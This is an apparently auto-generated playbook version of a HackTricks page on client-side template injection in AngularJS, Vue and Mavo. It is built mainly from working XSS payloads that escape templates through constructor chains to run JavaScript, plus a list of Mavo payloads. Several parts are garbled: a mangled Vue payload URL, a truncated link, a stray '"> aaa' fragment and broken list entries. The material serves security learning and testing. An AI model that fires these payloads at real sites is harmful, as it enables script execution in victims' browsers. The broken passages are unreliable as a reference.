# Client Side Template Injection (CSTI)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-21D0260226B1D373`
> Repository: shishirsub10/hacktricks
> Original path: pentesting-web/client-side-template-injection-csti.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/client-side-template-injection-csti.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Unknown
**Difficulty:** 

## Description

It is like a Server Side Template Injection but in the client. The SSTI can allow you to execute code on the remote server, the CSTI could allow you to execute arbitrary JavaScript code in the victim's browser. Testing for this vulnerability is very similar as in the case of SSTI, the interpreter expects a template and will execute it. For example, with a payload like {{ 7-7 }}, if the app is vulnerable you will see a 0, and if not, you will see the original: {{ 7-7 }}

## Concept

It is like a Server Side Template Injection but in the client. The SSTI can allow you to execute code on the remote server, the CSTI could allow you to execute arbitrary JavaScript code in the victim's browser. Testing for this vulnerability is very similar as in the case of SSTI, the interpreter expects a template and will execute it. For example, with a payload like {{ 7-7 }}, if the app is vulnerable you will see a 0, and if not, you will see the original: {{ 7-7 }}

## Objective

Reproduce the documented solution for Client Side Template Injection (CSTI) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- AngularJS
- VueJS
- V3
- V2

## Tools

burpsuite

## Phases

### analysis: AngularJS

AngularJS is a widely-used JavaScript framework that interacts with HTML through attributes known as directives, a notable one being ng-app. This directive allows AngularJS to process the HTML content, enabling the execution of JavaScript expressions inside double curly braces. In scenarios where user input is dynamically inserted into the HTML body tagged with ng-app, it's possible to execute arbitrary JavaScript code. This can be achieved by leveraging the syntax of AngularJS within the input.

**Expected:** {{$on.constructor('alert(1)')()}}
{{constructor.constructor('alert(1)')()}}

### analysis: VueJS

You can find a vulnerable Vue implementation in https://vue-client-side-template-injection-example.azu.now.sh/\ Working payload: https://vue-client-side-template-injection-example.azu.now.sh/?name=%7B%7Bthis.constructor.constructor(%27alert(%22foo%22)%27)()%7D%%27\)\(\)%7D%7D) And the source code of the vulnerable example here: https://github.com/azu/vue-client-side-template-injection-example A really good post on CSTI in VUE can be found in https://portswigger.net/research/evading-defences-usin

Documented artifact:

"> aaa

### analysis: **V3**

Credit: Gareth Heyes, Lewis Ardern & PwnFunction

**Expected:** {{_openBlock.constructor('alert(1)')()}}

### analysis: **V2**

Credit: Mario Heiderich Check more VUE payloads in https://portswigger.net/web-security/cross-site-scripting/cheat-sheet#vuejs-reflected

**Expected:** {{constructor.constructor('alert(1)')()}}

### analysis: Mavo

Payload: More payloads in https://portswigger.net/research/abusing-javascript-frameworks-to-bypass-xss-mitigations

**Expected:** [7*7]
[(1,alert)(1)]
{{top.alert(1)}}
[self.alert(1)]
javascript:alert(1)%252f%252f..%252fcss-images
[Omglol mod 1 mod self.alert (1) andlol]
[''=''or self.alert(lol)]
test
lolxself.alert('lol')lolx
test
[self.alert(1)mod1]

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `pentesting-web/client-side-template-injection-csti.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/client-side-template-injection-csti.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
